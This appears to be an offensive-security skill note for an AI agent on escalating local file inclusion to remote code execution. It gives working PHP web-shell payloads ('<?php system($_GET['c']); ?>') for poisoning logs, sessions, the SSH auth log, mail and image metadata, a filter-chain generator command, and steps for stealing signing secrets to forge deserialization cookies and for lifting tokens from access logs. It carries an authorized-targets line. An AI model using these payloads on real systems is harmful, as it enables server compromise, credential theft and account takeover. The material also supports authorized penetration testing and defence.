# LFI -> RCE: poisoning, filter-chain, and the read->secret->RCE pivot

Distilled from notes 02, 03, 04, 05, 11. Paraphrased. Once an LFI EXECUTES the included file, you need any server-writable location you control - or the no-file filter chain. Also: a plain READ of the right secret is itself an RCE pivot.

## Route A - the no-writable-file php-filter chain (modern, reliable)
`php://filter` with a long `convert.iconv.*` chain can make the filter GENERATE arbitrary bytes from nothing, so a read-only `php://filter` LFI emits a PHP payload that then executes. No log, no upload, no writable path needed. Automate with the loknop gist generator or Synacktiv `php_filter_chains_oracle_exploit` / `php_filter_chain_generator.py --chain '<?php system("id");?>'`. Use when poisoning targets aren't reachable. (notes 02,03,04)

## Route B - write-then-include (poison a server-written file, then include it)
Pick the most reliable target available:
1. **PHP session file** (most reliable - deterministic path from the cookie, every PHP app has one): data at `/var/lib/php/sessions/sess_<PHPSESSID>` (or `/var/lib/php5/sess_<id>`). Get a controlled value into `$_SESSION` (a stored username/lang/pref field = `<?php system($_GET['c']); ?>`), then `?file=/var/lib/php/sessions/sess_<PHPSESSID>&c=id`. (notes 02,05)
2. **Access log**: `User-Agent: <?php system($_GET['c']); ?>` (or the request line/Referer), then `?page=/var/log/apache2/access.log&c=id` (also `/var/log/nginx/access.log`, `/var/log/httpd/access_log`). (notes 02,03,04)
3. **SSH auth.log**: `ssh '<?php system($_GET["c"]); ?>'@target` - login fails but the username is logged - then include `/var/log/auth.log`. (note 04)
4. **`/proc/self/environ`**: include it with a PHP `User-Agent` reflected into the CGI environ. `/proc/<PID>/fd/<FD>` brute-force is a fallback. (note 02)
5. **Mail**: send mail to `user@localhost` containing PHP, include `/var/mail/<user>` or `/var/spool/mail/<user>`. (note 02)
6. **Uploaded-file metadata**: inject `<?php system($_GET['c']);?>` into an image/doc's EXIF/metadata (keeps it a valid file), then include the stored upload path. (notes 02,04; cross-ref file-upload)

## Route C - read -> framework secret -> serialized/cookie RCE (GitLab $20k, note 11)
A plain arbitrary-READ is an RCE pivot on many frameworks:
1. Read the signing secret via traversal/LFI: Rails `config/secrets.yml` (`secret_key_base`), Django `settings.py` (`SECRET_KEY`), ASP.NET `web.config` (machineKey), Flask `SECRET_KEY`.
2. Forge a signed, serialized cookie the framework will deserialize: GitLab used `cookies_serializer = :hybrid` + an `experimentation_subject_id` cookie holding a Marshalled `DeprecatedInstanceVariableProxy`+ERB gadget -> command exec.
(This hands off to the insecure-deserialization skill for the gadget; the point here is the file READ is the way in.) Also: read `wp-config.php` AUTH salts -> forge WordPress auth cookies -> admin.

## Route D - access-log token theft (auth bypass, no code exec) (note 02)
If the app passes `?token=`/`AuthenticationToken`/`sid`/`access_token` in the URL, it's written to the access log. Read the access log via the LFI, grep the token (decode if the read is base64), replay it -> full auth bypass without any RCE.

## Prove safely
One benign `id`/computed-marker for RCE; redact any secret you read. Where you poisoned a log/session, note it for cleanup. Authorized targets only (see ../../CLAUDE.md).
